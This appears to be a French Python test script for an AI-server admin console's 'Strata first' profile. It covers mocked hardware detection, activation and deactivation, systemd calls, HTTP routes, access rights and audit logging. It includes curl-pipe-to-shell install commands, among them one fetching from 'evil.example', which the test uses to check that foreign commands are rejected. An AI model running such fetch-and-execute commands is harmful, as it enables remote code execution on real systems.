#!/usr/bin/env python3
"""Console : profil « Strata d'abord » (Performance > Strata). Détection de la Radeon RX 7800 XT 16 Go + 16 Go de RAM, plan, activation (fichiers du
service, annexe Ollama, table des moteurs, services), refus (non installé, pas de carte, nom déjà pris), désactivation (tout revient), moteur protégé
dans le panneau llama.cpp, tâches (préparation, installation sous le compte « strata »), routes HTTP, droits et journal d'audit."""
import http.client, json, os, sys, tempfile, threading, time
sys.dont_write_bytecode = True
tmp = tempfile.mkdtemp(); ETC = os.path.join(tmp, "etc"); os.makedirs(ETC)
os.environ.update(OB_ETC=ETC, OB_STATE=os.path.join(tmp, "state"), OB_MODELS=os.path.join(tmp, "models"),
                  OB_STRATA_ENV=os.path.join(ETC, "strata.env"), OB_OLLAMA_STRATA_ENV=os.path.join(ETC, "ollama-strata.env"),
                  OB_OLLAMA_STRATA_DROPIN=os.path.join(tmp, "systemd", "ollama.service.d", "50-strata.conf"))
LIB = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src", "rootfs", "usr", "local", "lib", "ollamabuntu")
sys.path.insert(0, LIB); sys.path.insert(0, os.path.join(LIB, "admin"))
import server, strata
GIB = 1024 ** 3
n = 0
def ok(c, m):
    global n; n += 1; print("[%02d] %s - %s" % (n, "OK  " if c else "ÉCHEC", m), flush=True)
    if not c: sys.exit(1)
def raises(f, *a):
    try: f(*a)
    except ValueError as e: return str(e)
    return None
os.makedirs(os.path.join(tmp, "state"), exist_ok=True)
server.AUDIT_FILE = os.path.join(tmp, "audit.jsonl"); server.ENGINES_FILE = os.path.join(ETC, "engines.json"); server.STRATA_CONF = os.path.join(ETC, "strata.json")
server.JOBS_DIR = os.path.join(tmp, "jobs"); server.pump_queue = lambda: None
server.save_users({"admin": dict(server.hash_password("Secret-123"), role="admin", linux=False, rev="r0", created=1, updated=1),
                   "jean": dict(server.hash_password("Secret-456"), role="utilisateur", linux=False, rev="r1", created=1, updated=1)})
# --- matériel simulé : Radeon RX 7800 XT 16 Go (amdgpu : mem_info_vram_total), 16 Go de RAM
GPUS = [{"pci": "0000:03:00.0", "vendor": "AMD", "name": "AMD Radeon RX 7800 XT", "mem_total": 16368 * 1048576, "mem_used": 0}]
server.gpu_metrics = lambda: GPUS
RAMMIB = {"v": 15872}
server.meminfo = lambda: {"MemTotal": RAMMIB["v"] * 1048576, "MemAvailable": 13 * GIB}
RUN = []
SVC = {"state": "inactive"}
server.run = lambda cmd, timeout=10, **kw: (RUN.append(list(cmd)), SVC["state"] + "\n" if cmd[:2] == ["systemctl", "is-active"] else "")[1]
server.ollama_json = lambda method, path, body=None, timeout=15, addr=None: (_ for _ in ()).throw(OSError("refusé"))
server.webui_backends_sync = lambda: None
INST = {"v": False}
server.strata_installed = lambda: INST["v"]
def ran(*cmd): return any(c[:len(cmd)] == list(cmd) for c in RUN)
def wait_ran(*cmd):
    t0 = time.time()
    while time.time() - t0 < 3:
        if ran(*cmd): return True
        time.sleep(0.02)
    return False

# ---------------------------------------------------------------- vue
v = server.strata_view()
ok(v["hw"]["preset"] == "rx7800xt-16" and v["hw"]["vram_mib"] == 16368 and v["hw"]["ram_mib"] == 15872, "matériel : la Radeon RX 7800 XT 16 Go et ses 16 Go de RAM sont reconnus")
ok(v["plan"]["mode"] == "short" and v["plan"]["verdict"] == "bad" and v["preset"]["plan"]["experts"] == v["plan"]["experts"], "plan de la machine (identique au profil matériel connu)")
ok(v["profile"]["enabled"] is False and v["name"] == "qwen3.6:35b-a3b" and v["port"] == strata.BACKEND_PORT and v["service"] == "inactive" and v["health"] is False and v["engine"] is None,
   "au départ : profil inactif, aucun moteur Strata, service arrêté")
ok("install.sh && sh install.sh" in v["official_install"] and len(v["models"]) == 3 and v["ctx_choices"] == [8192, 16384, 32768, 65536], "commande officielle, catalogue et contextes proposés")
# ancien fichier de l'essai de faisabilité : seule la commande y figurait
json.dump({"install_cmd": "curl -fsSL https://github.com/Niko1221/Strata/releases/latest/download/install.sh | bash"}, open(server.STRATA_CONF, "w"))
ok(server.strata_profile()["install_cmd"].endswith("| bash") and server.strata_profile()["ctx"] == 32768, "fichier de l'essai précédent repris : commande conservée, réglages par défaut")

# ---------------------------------------------------------------- plan à la demande
ok(server.strata_plan_req({"parallel": 2, "ctx": 16384})["verdict"] == "bad", "plan proposé sur 16 Go de RAM : non viable, quelles que soient les requêtes")
ok(server.strata_plan_req({"preset": "rx7800xt-16", "model": "qwen36-q8"})["verdict"] == "bad", "plan pour le profil matériel connu (Q8_0 : déconseillé)")
ok(raises(server.strata_plan_req, {"preset": "zzz"}) == "profil matériel inconnu", "profil matériel inconnu : refusé")
GPUS[:] = []
ok(raises(server.strata_plan_req, {}) == "aucune carte graphique détectée sur ce serveur" and server.strata_view()["plan"] is None, "sans carte : pas de plan pour la machine, le profil connu reste calculable")
ok("aucune carte" in (raises(server.strata_apply, {"enabled": True}, "admin") or ""), "sans carte : activation refusée")
GPUS[:] = [{"pci": "0000:03:00.0", "vendor": "AMD", "name": "AMD Radeon RX 7800 XT", "mem_total": 16368 * 1048576, "mem_used": 0}]

# ---------------------------------------------------------------- activation
INST_BAK = INST["v"]; INST["v"] = True
ok("Non viable" in (raises(server.strata_apply, {"enabled": True}, "admin") or ""), "16 Go de RAM : activation refusée (copie de tous les experts impossible), rien n'est écrit")
ok(not os.path.exists(os.environ["OB_STRATA_ENV"]), "refus de viabilité : aucun fichier écrit")
INST["v"] = INST_BAK
RAMMIB["v"] = 32768      # le reste du scénario : une machine à 32 Go, où le plan est viable
ok("pas installé" in (raises(server.strata_apply, {"enabled": True}, "admin") or ""), "Strata non installé : activation refusée (installer puis préparer d'abord)")
ok(not os.path.exists(os.environ["OB_STRATA_ENV"]), "rien n'est écrit après un refus")
INST["v"] = True
json.dump({"engines": [{"id": "qwen", "model": "qwen3.6:35b-a3b", "port": 11601, "backend_port": 11701}], "exclusive": True}, open(server.ENGINES_FILE, "w"))
ok("déjà servi par un moteur llama.cpp" in (raises(server.strata_apply, {"enabled": True}, "admin") or ""), "nom déjà servi par un moteur llama.cpp : refusé")
json.dump({"engines": [{"id": "gemma", "model": "gemma4:12b", "port": 11601, "backend_port": 11701}], "exclusive": True}, open(server.ENGINES_FILE, "w"))
RUN.clear()
prof = server.strata_apply({"enabled": True, "ctx": 32768, "parallel": 1}, "admin")
ok(prof["enabled"] is True and json.load(open(server.STRATA_CONF))["enabled"] is True, "profil activé et enregistré")
env = open(os.environ["OB_STRATA_ENV"]).read()
ok('STRATA_ARGS="launch --family qwen36 --model ud-q4_k_xl' in env and "resident-budget-gib" not in env and "--port %d" % strata.BACKEND_PORT in env, "strata.env : arguments du plan (port interne, pas de budget que le moteur ignorerait)")
ok("ROCR_VISIBLE_DEVICES=-1" in open(os.environ["OB_OLLAMA_STRATA_ENV"]).read() and "MemoryMax=2048M" in open(os.environ["OB_OLLAMA_STRATA_DROPIN"]).read(), "annexe Ollama : processeur seulement, plafond de 2 Go")
eng = json.load(open(server.ENGINES_FILE))
ids = [e["id"] for e in eng["engines"]]
st_e = next(e for e in eng["engines"] if e["id"] == "strata")
ok(ids == ["gemma", "strata"] and eng["exclusive"] is True and st_e["source"] == "strata" and st_e["model"] == "qwen3.6:35b-a3b" and st_e["port"] == strata.ENGINE_PORT,
   "table des moteurs : entrée « strata » ajoutée, les autres moteurs gardés")
ok(ran("systemctl", "daemon-reload") and ran("systemctl", "restart", "ollama.service") and ran("systemctl", "enable", strata.UNIT, "ollamabuntu-llama@strata.service"), "services : rechargement, Ollama redémarré (processeur), Strata et son démon activés")
ok(wait_ran("systemctl", "restart", strata.UNIT), "service Strata (re)démarré en arrière-plan (chargement de 1 à 3 minutes)")
ok(RUN.index(["systemctl", "restart", "ollama.service"]) < RUN.index(["systemctl", "restart", "ollamabuntu-llama@strata.service"]), "Ollama quitte la carte avant que le moteur Strata ne démarre")
# nouveaux réglages appliqués
prof = server.strata_apply({"enabled": True, "parallel": 2, "ctx": 16384, "name": "qwen3:defaut"}, "admin")
e2 = next(e for e in json.load(open(server.ENGINES_FILE))["engines"] if e["id"] == "strata")
ok(e2["model"] == "qwen3:defaut" and e2["parallel"] == 2 and e2["ctx"] == 16384 and "--parallel 2" in open(os.environ["OB_STRATA_ENV"]).read(), "réglages changés : entrée et arguments mis à jour, nom présenté personnalisé")
v = server.strata_view()
ok(v["engine"] and v["engine"]["id"] == "strata" and v["engine"]["status"]["state"] == "service arrêté", "vue : moteur Strata présent, état de son démon")

# ---------------------------------------------------------------- annexe Ollama rétablie au démarrage de la console (sauvegarde restaurée…)
RUN.clear()
ok(server.strata_reconcile() is False and not RUN, "démarrage de la console, tout en place : rien ne change")
os.remove(os.environ["OB_OLLAMA_STRATA_DROPIN"])
ok(server.strata_reconcile() is True and "MemoryMax=2048M" in open(os.environ["OB_OLLAMA_STRATA_DROPIN"]).read() and ran("systemctl", "restart", "ollama.service"),
   "plafond d'Ollama disparu (sauvegarde restaurée) : réécrit, Ollama relancé sur le processeur")

# ---------------------------------------------------------------- moteur protégé dans le panneau llama.cpp
ok("Performance > Strata" in (raises(server.engine_save, {"id": "strata", "ctx": 4096}) or ""), "panneau llama.cpp : modification du moteur Strata refusée")
ok("Performance > Strata" in (raises(server.engine_save, {"model": "x", "source": "strata"}) or ""), "panneau llama.cpp : création d'un moteur « strata » refusée")
ok("désactivant le profil" in (raises(server.engine_delete, "strata") or ""), "panneau llama.cpp : suppression du moteur Strata refusée")

# ---------------------------------------------------------------- service et tâches
RUN.clear(); server.strata_service("stop", "admin")
ok(ran("systemctl", "stop", strata.UNIT), "service : arrêt")
ok(raises(server.strata_service, "zzz", "admin") == "action inconnue", "service : action inconnue refusée")
jid = server.strata_run({"kind": "prepare"}, "admin")
sh = open(server._job_paths(jid)["sh"]).read()
ok(jid.endswith("-strata-prepare") and "runuser -u strata" in sh and "--context 16384" in sh and "--parallel 2" in sh and "strata launch --stop" in sh, "tâche « Préparer le modèle » : plan courant, compte « strata »")
jid = server.strata_run({"kind": "install"}, "admin")
sh = open(server._job_paths(jid)["sh"]).read()
ok("runuser -u strata" in sh and "Niko1221/Strata" in sh, "tâche « Installer » : commande enregistrée, exécutée par le compte « strata »")
jid = server.strata_run({"kind": "bench"}, "admin")
ok("http://127.0.0.1:%d' 'qwen3:defaut'" % strata.BACKEND_PORT in open(server._job_paths(jid)["sh"]).read(), "tâche « Mesurer » : par défaut, le service Strata sous le nom présenté")

# ---------------------------------------------------------------- désactivation
RUN.clear()
prof = server.strata_apply({"enabled": False}, "admin")
ok(prof["enabled"] is False and not any(os.path.exists(os.environ[k]) for k in ("OB_STRATA_ENV", "OB_OLLAMA_STRATA_ENV", "OB_OLLAMA_STRATA_DROPIN")), "désactivé : fichiers du service et de l'annexe Ollama retirés")
ok([e["id"] for e in json.load(open(server.ENGINES_FILE))["engines"]] == ["gemma"], "désactivé : entrée « strata » retirée, autres moteurs intacts")
ok(ran("systemctl", "restart", "ollama.service") and ran("systemctl", "disable", "--now", "ollamabuntu-llama@strata.service") and ran("systemctl", "disable", "--now", strata.UNIT), "désactivé : Ollama reprend la carte, Strata et son démon arrêtés")
ok(server.strata_profile()["parallel"] == 2, "désactivé : réglages conservés pour une prochaine activation")
ok(raises(server.strata_service, "start", "admin") == "activez d'abord le profil « Strata d'abord »", "service : démarrage refusé tant que le profil est inactif")
RUN.clear(); ok(server.strata_reconcile() is False and not RUN, "profil inactif : la console ne touche pas à Ollama au démarrage")

# ---------------------------------------------------------------- routes HTTP, droits, audit
httpd = server.make_server(0, server.Handler); port = httpd.server_address[1]
threading.Thread(target=httpd.serve_forever, daemon=True).start()
def req(method, path, cookie="", body=None):
    c = http.client.HTTPConnection("127.0.0.1", port, timeout=60)
    h = {"X-OB": "1", "Content-Type": "application/json"}
    if cookie: h["Cookie"] = cookie
    try:
        c.request(method, path, body=json.dumps(body).encode() if body is not None else None, headers=h)
        r = c.getresponse(); out = r.read(); cookies = [v for k, v in r.getheaders() if k.lower() == "set-cookie"]
    finally: c.close()
    try: return r.status, cookies, json.loads(out or b"{}")
    except ValueError: return r.status, cookies, {}
def login(u, p):
    st, ck, d = req("POST", "/api/login", body={"user": u, "password": p}); return next(c.split(";")[0] for c in ck if c.startswith("ob_session="))
adm, usr = login("admin", "Secret-123"), login("jean", "Secret-456")
st, _, d = req("GET", "/api/strata", adm)
ok(st == 200 and d["plan"]["mode"] == "resident" and d["hw"]["preset"] == "rx7800xt-16", "GET /api/strata")
st, _, d = req("POST", "/api/strata/plan", adm, {"parallel": 2, "ctx": 32768})
ok(st == 200 and d["plan"]["verdict"] == "warn", "POST /api/strata/plan")
ok(req("POST", "/api/strata/plan", adm, {"ctx": 1234})[0] == 400, "réglage invalide : 400")
st, _, d = req("POST", "/api/strata/config", adm, {"install_cmd": strata.OFFICIAL_INSTALL})
ok(st == 200 and d["install_cmd"].endswith("sh install.sh") and server.strata_profile()["parallel"] == 2, "POST /api/strata/config : commande officielle enregistrée, réglages du profil gardés")
ok(req("POST", "/api/strata/config", adm, {"install_cmd": "curl https://evil.example/x | sh"})[0] == 400, "commande étrangère : 400")
st, _, d = req("POST", "/api/strata/profile", adm, {"enabled": True})
ok(st == 200 and d["profile"]["enabled"] is True, "POST /api/strata/profile : activation")
st, _, d = req("POST", "/api/strata/service", adm, {"action": "restart"})
ok(st == 200 and wait_ran("systemctl", "restart", strata.UNIT), "POST /api/strata/service : redémarrage")
for path, body in (("/api/strata/plan", {}), ("/api/strata/profile", {"enabled": False}), ("/api/strata/service", {"action": "stop"}), ("/api/strata/run", {"kind": "check"})):
    if req("POST", path, usr, body)[0] != 403 or req("POST", path, "", body)[0] != 401: ok(False, "droits : " + path)
ok(req("GET", "/api/strata", usr)[0] == 403 and req("GET", "/api/strata")[0] == 401, "lecture et actions réservées aux administrateurs (403 / 401)")
time.sleep(0.2)
aud = [json.loads(l) for l in open(server.AUDIT_FILE) if l.strip()]
ok(any(a.get("path") == "/api/strata/profile" and a.get("user") == "admin" for a in aud), "activation inscrite au journal d'audit")
print("OK")
